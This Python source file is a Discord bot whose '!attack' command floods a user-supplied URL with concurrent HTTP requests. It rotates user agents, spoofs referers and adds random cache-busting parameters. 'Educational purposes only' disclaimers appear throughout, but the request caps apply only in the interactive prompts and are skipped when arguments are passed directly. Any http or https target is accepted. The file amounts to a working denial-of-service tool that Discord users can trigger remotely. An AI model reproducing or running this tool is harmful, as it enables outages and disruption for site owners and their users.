import discord
from discord.ext import commands
import asyncio
import aiohttp
import random
import logging
from typing import Optional
import re

# Configure logging
logging.basicConfig(level=logging.INFO, format='%(asctime)s - %(levelname)s - %(message)s')

# Bot configuration
intents = discord.Intents.default()
intents.message_content = True
bot = commands.Bot(command_prefix='!', intents=intents)

# Educational warning message
WARNING_MESSAGE = """
⚠️ **EDUCATIONAL PURPOSES ONLY** ⚠️
This bot is for **educational and authorized testing purposes only**.
- Only use on systems you own or have explicit permission to test
- Unauthorized use against systems you don't own is illegal
- This tool demonstrates HTTP request concepts
- Use responsibly and ethically
"""

# User agents and referers for educational demonstration
USER_AGENTS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.124 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:89.0) Gecko/20100101 Firefox/89.0",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/14.1.1 Safari/605.1.15",
]

REFERERS = [
    "https://www.google.com/",
    "https://www.bing.com/",
    "https://duckduckgo.com/",
    "https://github.com/",
    "https://stackoverflow.com/",
]

class AttackSession:
    """Represents an educational testing session"""
    def __init__(self, url: str, threads: int, rate: float):
        self.url = url
        self.threads = threads
        self.rate = rate
        self.running = False
        self.total_requests = 0
    
    async def make_request(self, session: aiohttp.ClientSession):
        """Make a single HTTP request for educational purposes"""
        try:
            headers = {
                'User-Agent': random.choice(USER_AGENTS),
                'Referer': random.choice(REFERERS)
            }
            
            # Add random query parameter for educational demonstration
            random_param = ''.join(chr(random.randint(65, 90)) for _ in range(random.randint(3, 8)))
            test_url = f"{self.url}?test={random_param}"
            
            async with session.get(test_url, headers=headers, timeout=5) as response:
                self.total_requests += 1
                if response.status == 200:
                    logging.info(f"Educational request {self.total_requests}: Successful to {test_url}")
                else:
                    logging.warning(f"Educational request {self.total_requests}: Status {response.status}")
                
                return response.status
                
        except Exception as e:
            logging.error(f"Educational request error: {str(e)}")
            return None
    
    async def worker(self):
        """Worker coroutine for educational requests"""
        async with aiohttp.ClientSession() as session:
            while self.running:
                tasks = [self.make_request(session) for _ in range(self.threads)]
                await asyncio.gather(*tasks, return_exceptions=True)
                
                # Control request rate
                if self.rate > 0:
                    await asyncio.sleep(1.0 / self.rate)

# Store active sessions (in production, use a database)
active_sessions = {}

def validate_url(url: str) -> Optional[str]:
    """Validate URL format for educational purposes"""
    if not re.match(r'^https?://', url):
        return None
    
    # Additional validation can be added here
    # For educational purposes, we allow localhost and private IPs
    # In production, you might want to restrict this
    
    return url

@bot.event
async def on_ready():
    print(f'{bot.user} has connected to Discord!')
    print(WARNING_MESSAGE)

@bot.command(name='attack', help='Educational HTTP testing tool')
async def attack_command(ctx, url: Optional[str] = None, threads: Optional[int] = None, rate: Optional[float] = None):
    """Educational command to demonstrate HTTP request concepts"""
    
    # Send educational warning
    warning_embed = discord.Embed(
        title="⚠️ EDUCATIONAL TOOL ⚠️",
        description=WARNING_MESSAGE,
        color=discord.Color.orange()
    )
    await ctx.send(embed=warning_embed)
    
    # If no parameters provided, start interactive setup
    if not url:
        # Step 1: Get URL
        await ctx.send("**Step 1/3**: Please enter the URL for educational testing (must include http:// or https://):")
        
        def check_url(m):
            return m.author == ctx.author and m.channel == ctx.channel
        
        try:
            msg = await bot.wait_for('message', timeout=30.0, check=check_url)
            url = msg.content.strip()
        except asyncio.TimeoutError:
            await ctx.send("Timeout. Please use the command again.")
            return
    
    # Validate URL
    validated_url = validate_url(url)
    if not validated_url:
        await ctx.send("❌ Invalid URL format. Please include http:// or https://")
        return
    
    # Step 2: Get threads
    if threads is None:
        await ctx.send("**Step 2/3**: Enter number of concurrent requests (1-10, for educational purposes):")
        
        def check_threads(m):
            return m.author == ctx.author and m.channel == ctx.channel and m.content.isdigit()
        
        try:
            msg = await bot.wait_for('message', timeout=30.0, check=check_threads)
            threads = int(msg.content)
            threads = max(1, min(threads, 10))  # Limit for educational purposes
        except asyncio.TimeoutError:
            await ctx.send("Timeout. Please use the command again.")
            return
    
    # Step 3: Get rate
    if rate is None:
        await ctx.send("**Step 3/3**: Enter request rate (requests per second, 0.1-5.0 for educational purposes):")
        
        def check_rate(m):
            try:
                value = float(m.content)
                return m.author == ctx.author and m.channel == ctx.channel and 0.1 <= value <= 5.0
            except ValueError:
                return False
        
        try:
            msg = await bot.wait_for('message', timeout=30.0, check=check_rate)
            rate = float(msg.content)
            rate = max(0.1, min(rate, 5.0))  # Limit for educational purposes
        except asyncio.TimeoutError:
            await ctx.send("Timeout. Please use the command again.")
            return
    
    # Create session
    session_id = ctx.message.id
    session = AttackSession(validated_url, threads, rate)
    active_sessions[session_id] = session
    
    # Start educational testing
    embed = discord.Embed(
        title="🎓 Educational Testing Started",
        color=discord.Color.blue()
    )
    embed.add_field(name="Target URL", value=f"`{validated_url}`", inline=False)
    embed.add_field(name="Concurrent Requests", value=threads, inline=True)
    embed.add_field(name="Request Rate", value=f"{rate}/sec", inline=True)
    embed.add_field(name="Session ID", value=str(session_id), inline=False)
    embed.set_footer(text="This is for educational purposes only")
    
    await ctx.send(embed=embed)
    
    # Start the educational testing session
    session.running = True
    try:
        await asyncio.wait_for(session.worker(), timeout=30.0)  # Limit to 30 seconds for education
    except asyncio.TimeoutError:
        pass
    finally:
        session.running = False
    
    # Send results
    results_embed = discord.Embed(
        title="🎓 Educational Testing Complete",
        color=discord.Color.green()
    )
    results_embed.add_field(name="Total Requests Made", value=session.total_requests, inline=False)
    results_embed.add_field(name="Duration", value="30 seconds", inline=True)
    results_embed.add_field(name="Average Rate", value=f"{session.total_requests/30:.1f}/sec", inline=True)
    results_embed.set_footer(text="Educational demonstration complete")
    
    await ctx.send(embed=results_embed)
    
    # Clean up
    if session_id in active_sessions:
        del active_sessions[session_id]

@bot.command(name='stop', help='Stop educational testing session')
async def stop_command(ctx, session_id: Optional[str] = None):
    """Stop an educational testing session"""
    if not active_sessions:
        await ctx.send("No active educational sessions found.")
        return
    
    if session_id:
        try:
            session_id_int = int(session_id)
            if session_id_int in active_sessions:
                active_sessions[session_id_int].running = False
                await ctx.send(f"Stopped educational session {session_id}")
            else:
                await ctx.send("Session not found.")
        except ValueError:
            await ctx.send("Invalid session ID.")
    else:
        # Stop all sessions
        for sid, session in list(active_sessions.items()):
            session.running = False
        await ctx.send("Stopped all educational sessions.")

@bot.command(name='status', help='Check educational session status')
async def status_command(ctx):
    """Check status of educational testing sessions"""
    if not active_sessions:
        await ctx.send("No active educational sessions.")
        return
    
    embed = discord.Embed(
        title="📊 Educational Session Status",
        color=discord.Color.purple()
    )
    
    for session_id, session in active_sessions.items():
        status = "Running" if session.running else "Stopped"
        embed.add_field(
            name=f"Session {session_id}",
            value=f"URL: `{session.url}`\nThreads: {session.threads}\nRate: {session.rate}/sec\nStatus: {status}\nRequests: {session.total_requests}",
            inline=False
        )
    
    await ctx.send(embed=embed)

# Error handler
@attack_command.error
async def attack_error(ctx, error):
    if isinstance(error, commands.MissingRequiredArgument):
        await ctx.send("Missing parameters. Usage: `!attack` or `!attack <url> <threads> <rate>`")
    else:
        await ctx.send(f"An error occurred: {str(error)}")

# Run the bot (replace with your actual token)
TOKEN = 'YOUR_DISCORD_BOT_TOKEN_HERE'

if __name__ == "__main__":
    print("Starting educational Discord bot...")
    print(WARNING_MESSAGE)
    bot.run(TOKEN)